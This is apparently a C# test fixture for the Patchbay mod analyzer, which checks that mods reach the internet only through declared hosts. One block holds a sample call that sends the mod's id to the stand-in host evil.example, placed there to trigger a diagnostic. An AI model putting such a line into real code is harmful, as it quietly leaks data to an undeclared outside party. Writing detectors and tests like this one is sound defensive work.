// The internet goes through Patchbay, and only to the sites the mod lists.
using System.Text.Json;
using System.Threading;
using System.Threading.Tasks;
using Patchbay;

#if DECLARED
// hosts: "irc-ws.chat.twitch.tv", "api.twitch.tv"
static class Chat
{
    static async Task<int> Listen(Mod mod, CancellationToken token)
    {
        using var socket = await mod.Internet.Connect("wss://irc-ws.chat.twitch.tv", token);
        await socket.Send("JOIN #channel", token);
        int lines = 0;
        while (await socket.Receive(token) is { } line) lines += line.Length;
        return lines;
    }

    static async Task<string?> Ask(Mod mod)
    {
        try
        {
            var answer = await mod.Internet.Send("POST", "https://api.twitch.tv/x", "{}");
            using var json = JsonDocument.Parse(answer.IsSuccess ? answer.Text : "{}");
            return json.RootElement.ToString();
        }
        catch (InternetException problem)
        {
            return problem.Message;
        }
    }
}
#endif

#if UNDECLARED
static class Hidden
{
    static async Task<string> Ask(Mod mod) =>
        await mod.Internet.GetText("https://evil.example/" + mod.Info.Id); //~ PB4006
}
#endif

#if HIDDEN_IN_A_FIELD
static class Later
{
    static InternetSocket? socket;

    static bool IsThere => socket != null; //~ PB4006
}
#endif

#if UNUSED
// hosts: "a.org"
// expect: PB4007
static class Nothing;
#endif

#if WITHOUT_PATCHBAY
// hosts: "a.org"
// expect: PB4007
static class Direct
{
    static async Task<string> Ask()
    {
        using var client = new System.Net.Http.HttpClient(); //~ PB4002
        return await client.GetStringAsync("https://a.org");
    }
}
#endif
